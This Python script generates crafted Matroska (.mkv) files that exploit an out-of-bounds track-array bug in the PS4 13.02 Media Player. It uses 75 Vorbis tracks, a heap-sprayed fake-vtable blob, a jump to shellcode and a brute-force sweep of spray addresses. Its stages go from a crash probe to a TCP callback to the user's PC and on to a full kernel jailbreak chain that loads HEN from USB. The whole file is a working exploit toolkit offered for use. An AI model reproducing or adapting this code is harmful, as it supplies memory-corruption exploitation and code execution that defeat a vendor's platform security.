#!/usr/bin/env python3
"""
gen_mkv_1302.py -- Matroska test-file generator for the PS4 13.02
media-player exploit test kit.

THE ORIGINAL MEDIA-PLAYER METHOD (no WebKit): a crafted .mkv is played with
the PS4's own Media Player app. 75 A_VORBIS audio tracks overflow the app's
track array (slot 74), a heap-sprayed CodecPrivate blob supplies a fake
vtable, and the app's own virtual-method dispatch jumps into shellcode.

THREE TEST STAGES (run them in this order, see TUTORIAL_1302.md):

  stage0   crash probe. NO offsets, NO PC connection needed. Answers the
           first question: "does the 13.02 Media Player have the same
           out-of-bounds bug?" Plays normally -> no bug. Crashes -> bug
           present, go to stage 1.

  diag     code-execution probe. Gadget-FREE "direct" dispatch variant: every
           8-byte slot of the spray blob = SPRAY_BASE, so if the hijacked
           virtual method is a plain call-through, execution lands straight
           on the shellcode -- NO becore.elf offsets needed at all. The
           shellcode TCP-calls your PC and reports. A line in the listener
           = your console executed our code.

  final    the full experiment (EXPERIMENTAL): userland chain + afterglow
           kernel stage + jailbreak writes + HEN from USB. Every step is
           reported to the PC listener, so whatever happens, we learn where
           13.02 stops.

Usage examples:
  python3 gen_mkv_1302.py stage0
  python3 gen_mkv_1302.py diag --ip 192.168.1.50
  python3 gen_mkv_1302.py sweep --ip 192.168.1.50 --count 32
  python3 gen_mkv_1302.py final --ip 192.168.1.50 --variant direct
"""

import argparse, os, struct, sys
from offsets_1302 import (SPRAY_BASE_DEFAULT, BECORE_CALL_RBX_OFF_1404,
                          BECORE_VTABLE33_OFF_1404)
from shellcode_1302 import diag_shellcode, final_shellcode

BLOB_SIZE   = 0x1000
SC_OFF      = 0x200          # shellcode starts at blob+0x200, jmp at blob+0
NUM_TRACKS  = 75             # 74 valid + the OOB 75th

MARKER_VTABLE = 0x4141414141414141   # crash marker ("AAAAAAAA")


# ------------------------- EBML encoding -----------------------------------
def vint(n):
    if n < 0x7f:     return bytes([n | 0x80])
    if n < 0x3fff:   return struct.pack(">H", n | 0x4000)
    if n < 0x1fffff: return struct.pack(">I", (n | 0x200000))[1:]
    if n < 0x0fffffff: return struct.pack(">I", n | 0x10000000)
    return b"\x01" + struct.pack(">Q", n)[1:]

def ebml(eid, data):
    if eid <= 0xff:       id_b = bytes([eid])
    elif eid <= 0xffff:   id_b = struct.pack(">H", eid)
    elif eid <= 0xffffff: id_b = struct.pack(">I", eid)[1:]
    else:                 id_b = struct.pack(">I", eid)
    return id_b + vint(len(data)) + data

def eu(eid, val, w=0):
    if w == 0:
        data = b"\x00" if val == 0 else val.to_bytes((val.bit_length() + 7) // 8, "big")
    else:
        data = val.to_bytes(w, "big")
    return ebml(eid, data)

def ef(eid, val):  return ebml(eid, struct.pack(">d", val))
def es(eid, s):    return ebml(eid, s.encode("ascii"))

ID_EBML=0x1a45dfa3; ID_EBMLVersion=0x4286; ID_EBMLReadVersion=0x42f7
ID_EBMLMaxIDLength=0x42f2; ID_EBMLMaxSizeLength=0x42f3
ID_DocType=0x4282; ID_DocTypeVersion=0x4287; ID_DocTypeReadVersion=0x4285
ID_Segment=0x18538067; ID_Info=0x1549a966; ID_TimestampScale=0x2ad7b1
ID_MuxingApp=0x4d80; ID_WritingApp=0x5741
ID_Tracks=0x1654ae6b; ID_TrackEntry=0xae; ID_TrackNumber=0xd7
ID_TrackUID=0x73c5; ID_TrackType=0x83; ID_FlagEnabled=0xb9; ID_FlagDefault=0x88
ID_CodecID=0x86; ID_CodecPrivate=0x63a2; ID_Audio=0xe1
ID_SamplingFreq=0xb5; ID_Channels=0x9f
ID_Cluster=0x1f43b675; ID_Timestamp=0xe7


# ------------------------- spray blob --------------------------------------
def build_spray_blob(shellcode, spray_base, variant, vtable14_abs):
    """
    One 0x1000-byte CodecPrivate blob. Layout (kept from the original
    media-player research method, see NOTICE in README.md):
      every 8-byte slot = spray_base  (a pointer that points at the blob
      itself, so anything read from the blob leads back to the blob)
      blob[0]    = jmp +0x1fb  -> shellcode at blob+0x200
      blob[0x58] = spray_base  (slot read by the vtable[33] path)
      blob[0x70] = dispatch target:
          variant "direct": spray_base itself -- gadget-free. If the app's
            virtual-method dispatch is a plain call-through, it jumps to
            spray_base = blob[0] = jmp -> shellcode. Needs NO becore.elf
            offsets at all.
          variant "gadget": becore_base + call_rbx_off -- the original
            research chain (14.04 offsets as reference; almost certainly
            wrong on 13.02 -- use only if direct fails AND you have
            measured 13.02 becore.elf offsets).
      blob[0x200:] = shellcode
    """
    blob = bytearray(BLOB_SIZE)
    for off in range(0, BLOB_SIZE, 8):
        struct.pack_into("<Q", blob, off, spray_base)
    for off in range(0, 0x100, 8):
        struct.pack_into("<Q", blob, off, 0)
    struct.pack_into("<Q", blob, 0x58, spray_base)
    struct.pack_into("<Q", blob, 0x70, vtable14_abs)
    blob[0] = 0xe9                          # jmp rel32 -> blob+0x200
    struct.pack_into("<i", blob, 1, SC_OFF - 5)
    sc = shellcode[:BLOB_SIZE - SC_OFF]
    blob[SC_OFF:SC_OFF + len(sc)] = sc
    return bytes(blob)


def build_crashprobe_blob(spray_base):
    """Stage 0 blob: same OOB trigger, but the dispatch targets are garbage
    markers, so a successful hijack CRASHES in a recognizable way instead of
    running code. blob[0] = int3, blob[0x70] = 0x4141414141414141."""
    blob = bytearray(BLOB_SIZE)
    for off in range(0, BLOB_SIZE, 8):
        struct.pack_into("<Q", blob, off, spray_base)
    for off in range(0, 0x100, 8):
        struct.pack_into("<Q", blob, off, 0)
    struct.pack_into("<Q", blob, 0x58, spray_base)
    struct.pack_into("<Q", blob, 0x70, MARKER_VTABLE)   # slot-14 crash marker
    blob[0] = 0xcc                          # int3 -- direct-dispatch crash
    for off in range(SC_OFF, BLOB_SIZE):
        blob[off] = 0xcc                     # fill: anything landing here traps
    return bytes(blob)


def valid_vorbis_ident_header():
    """A minimal valid Vorbis I identification header (30 bytes) for the
    control file: packet type 0x01 + 'vorbis' + version 0 + 2 channels +
    48000 Hz + bitrates 0 + framing flag 1."""
    h = b"\x01" + b"vorbis" + struct.pack("<I", 0) + bytes([2]) + \
        struct.pack("<I", 48000) + struct.pack("<I", 0) + struct.pack("<I", 0) + \
        struct.pack("<I", 0) + bytes([1])
    return h                                   # 30 bytes


def build_audio_track(num, codec_private=b"", default=0):
    audio = ebml(ID_Audio, ef(ID_SamplingFreq, 48000.0) + eu(ID_Channels, 2))
    te = (eu(ID_TrackNumber, num) + eu(ID_TrackUID, num * 0x100 + 1, 8) +
          eu(ID_TrackType, 2) + eu(ID_FlagEnabled, 1) + eu(ID_FlagDefault, default) +
          es(ID_CodecID, "A_VORBIS") +
          (ebml(ID_CodecPrivate, codec_private) if codec_private else b"") +
          audio)
    return ebml(ID_TrackEntry, te)


def build_mkv(tracks, app="mediaplayer-1302 test kit"):
    hdr = ebml(ID_EBML,
        eu(ID_EBMLVersion, 1) + eu(ID_EBMLReadVersion, 1) +
        eu(ID_EBMLMaxIDLength, 4) + eu(ID_EBMLMaxSizeLength, 8) +
        es(ID_DocType, "matroska") + eu(ID_DocTypeVersion, 4) +
        eu(ID_DocTypeReadVersion, 2))
    info = ebml(ID_Info, eu(ID_TimestampScale, 1000000) +
                es(ID_MuxingApp, app) + es(ID_WritingApp, app))
    cluster = ebml(ID_Cluster, eu(ID_Timestamp, 0))
    seg = ebml(ID_Segment, info + tracks + cluster)
    return hdr + seg


def build_oob_mkv(blob):
    """75 A_VORBIS tracks, every track carrying a copy of the same blob
    (heap spray + the 75th track performs the OOB write)."""
    tracks = b"".join(build_audio_track(i, blob) for i in range(1, NUM_TRACKS + 1))
    return build_mkv(ebml(ID_Tracks, tracks))


def build_control_mkv():
    """Valid 1-track Matroska. Must open and behave NORMALLY in Media Player.
    If the control file also crashes, the console has a general problem and
    the stage-0 probe result means nothing."""
    blob = valid_vorbis_ident_header() + b"\x00" * 26   # pad to 56 bytes
    tracks = build_audio_track(1, blob, default=1)
    return build_mkv(ebml(ID_Tracks, tracks), app="mediaplayer-1302 control")


def dispatch_target(variant, spray_base, becore_base, call_rbx_off):
    if variant == "direct":
        return spray_base                                # gadget-free
    if becore_base is None:
        raise SystemExit("[!] variant 'gadget' needs --becore-base (and "
                         "--call-rbx-off). On 13.02 these offsets are [UNKNOWN].")
    return becore_base + call_rbx_off


def resolve_variant(args, base):
    if args.variant == "gadget":
        becore_base = int(args.becore_base, 0) if args.becore_base else None
        call_rbx_off = int(args.call_rbx_off, 0)
        return dispatch_target("gadget", base, becore_base, call_rbx_off)
    return base                                          # direct: gadget-free


# ------------------------- commands ----------------------------------------
def cmd_stage0(args):
    spray_base = args.base
    out1, out2 = "test_stage0_crashprobe.mkv", "test_stage0_control.mkv"
    blob = build_crashprobe_blob(spray_base)
    open(out1, "wb").write(build_oob_mkv(blob))
    open(out2, "wb").write(build_control_mkv())
    for f in (out1, out2):
        print(f"[+] wrote {f} ({os.path.getsize(f)} bytes)")
    print()
    print("STAGE 0 -- crash probe, no offsets needed.")
    print("  1. Copy BOTH files to the root of a USB stick.")
    print("  2. Open Media Player on the 13.02 console, play test_stage0_control.mkv")
    print("     -> it must behave normally (opens, plays nothing, no crash).")
    print("  3. Now play test_stage0_crashprobe.mkv.")
    print("     -> if Media Player CRASHES / closes: the out-of-bounds bug is")
    print("        present in the 13.02 Media Player. Go to stage 1.")
    print("     -> if it behaves normally: no bug on 13.02 through this route,")
    print("        stop here (that IS the answer -- the media-player door is")
    print("        closed on your firmware).")


def cmd_diag(args):
    ip, port, base = args.ip, args.port, args.base
    vtable14 = resolve_variant(args, base)
    sc = diag_shellcode(ip, port, base)
    blob = build_spray_blob(sc, base, args.variant, vtable14)
    out = args.output or "test_stage1_diag.mkv"
    open(out, "wb").write(build_oob_mkv(blob))
    print(f"[+] wrote {out} ({os.path.getsize(out)} bytes)")
    print(f"    dispatch variant : {args.variant}"
          + ("" if args.variant == "direct" else f" (vtable14=0x{vtable14:x})"))
    print(f"    spray base       : 0x{base:x}")
    print(f"    shellcode        : {len(sc)} bytes, callback to {ip}:{port}")
    print()
    print("STAGE 1 -- code-execution probe.")
    print(f"  1. On your PC:  python3 listener_1302.py --port {port}")
    print(f"     (allow inbound TCP {port} in the PC firewall if asked)")
    print("  2. Copy the .mkv to the root of a USB stick, play it in Media Player.")
    print("  3. If the listener prints 'MP132' -> the 13.02 Media Player EXECUTED")
    print("     OUR CODE. That is the answer you were looking for.")
    print("     If nothing connects: try the sweep command (other spray bases),")
    print("     and re-read the outcome table in TUTORIAL_1302.md.")


def cmd_sweep(args):
    os.makedirs(args.dir, exist_ok=True)
    start, step, count = args.start, args.step, args.count
    print(f"[*] generating {count} diag MKVs: spray base 0x{start:x}, "
          f"step 0x{step:x}, variant {args.variant}")
    for i in range(count):
        base = start + i * step
        vtable14 = resolve_variant(args, base)
        sc = diag_shellcode(args.ip, args.port, base)
        blob = build_spray_blob(sc, base, args.variant, vtable14)
        fn = os.path.join(args.dir, f"diag_{i:03d}_base{base:012x}.mkv")
        open(fn, "wb").write(build_oob_mkv(blob))
    print(f"[+] wrote {count} files into {args.dir}/")
    print("    Play them one at a time with the listener running. When it")
    print("    prints a HIT line, the file name is the winning spray base.")


def cmd_final(args):
    ip, port, base = args.ip, args.port, args.base
    vtable14 = resolve_variant(args, base)
    sc = final_shellcode(ip, port)
    if len(sc) > BLOB_SIZE - SC_OFF:
        raise SystemExit(f"[!] final shellcode {len(sc)} B exceeds blob budget "
                         f"{BLOB_SIZE - SC_OFF} B -- shrink messages")
    blob = build_spray_blob(sc, base, args.variant, vtable14)
    out = args.output or "test_stage2_final.mkv"
    open(out, "wb").write(build_oob_mkv(blob))
    print(f"[+] wrote {out} ({os.path.getsize(out)} bytes)")
    print(f"    dispatch variant : {args.variant}")
    print(f"    spray base       : 0x{base:x}")
    print(f"    shellcode        : {len(sc)} bytes, reports to {ip}:{port}")
    print()
    print("STAGE 2 -- THE EXPERIMENT (unverified on 13.02 kernel).")
    print("  1. On your PC:  python3 listener_1302.py --port " + str(port))
    print("  2. Copy to USB root AND ALSO copy these two files to the USB root:")
    print("       bin/hen.bin            -> USB: hen.bin      (universal HEN)")
    print("       bin/patches/1302.bin   -> USB: kpatch.bin   (13.02 kpatch)")
    print("  3. Play the MKV in Media Player. The listener prints S1..S8 lines")
    print("     as the console goes. Whatever line it stops on tells us exactly")
    print("     how far a media-player jailbreak gets on 13.02. Nothing here is")
    print("     guaranteed -- that is what makes it an experiment.")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)

    p0 = sub.add_parser("stage0", help="crash probe + control (no IP needed)")
    p0.add_argument("--base", type=lambda x: int(x, 0), default=SPRAY_BASE_DEFAULT,
                    help="spray base guess (default 0x100000000)")

    for name, fn in (("diag", cmd_diag), ("final", cmd_final)):
        p = sub.add_parser(name)
        p.add_argument("--ip", required=True, help="your PC's LAN IP (listener)")
        p.add_argument("--port", type=int, default=9091)
        p.add_argument("--base", type=lambda x: int(x, 0), default=SPRAY_BASE_DEFAULT,
                       help="spray base guess (default 0x100000000)")
        p.add_argument("--variant", choices=["direct", "gadget"], default="direct",
                       help="direct = gadget-free (default); gadget = original "
                            "research chain (needs becore offsets)")
        p.add_argument("--becore-base", default=None,
                       help="[gadget variant] becore.elf runtime base, e.g. 0x80000000")
        p.add_argument("--call-rbx-off", default=hex(BECORE_CALL_RBX_OFF_1404),
                       help="[gadget variant] call-rbx gadget offset (default = 14.04 "
                            "reference value, almost certainly WRONG on 13.02)")
        p.add_argument("--output", "-o", default=None)
        p.set_defaults(fn=fn)

    p = sub.add_parser("sweep", help="spray-base bruteforce for the diag stage")
    p.add_argument("--ip", required=True)
    p.add_argument("--port", type=int, default=9091)
    p.add_argument("--start", type=lambda x: int(x, 0), default=SPRAY_BASE_DEFAULT)
    p.add_argument("--step", type=lambda x: int(x, 0), default=0x800000)
    p.add_argument("--count", type=int, default=32)
    p.add_argument("--variant", choices=["direct", "gadget"], default="direct")
    p.add_argument("--becore-base", default=None)
    p.add_argument("--call-rbx-off", default=hex(BECORE_CALL_RBX_OFF_1404))
    p.add_argument("--dir", default="sweep_diag")

    args = ap.parse_args()
    {"stage0": cmd_stage0, "sweep": cmd_sweep}.get(args.cmd, lambda a: a.fn(a))(args)


if __name__ == "__main__":
    main()
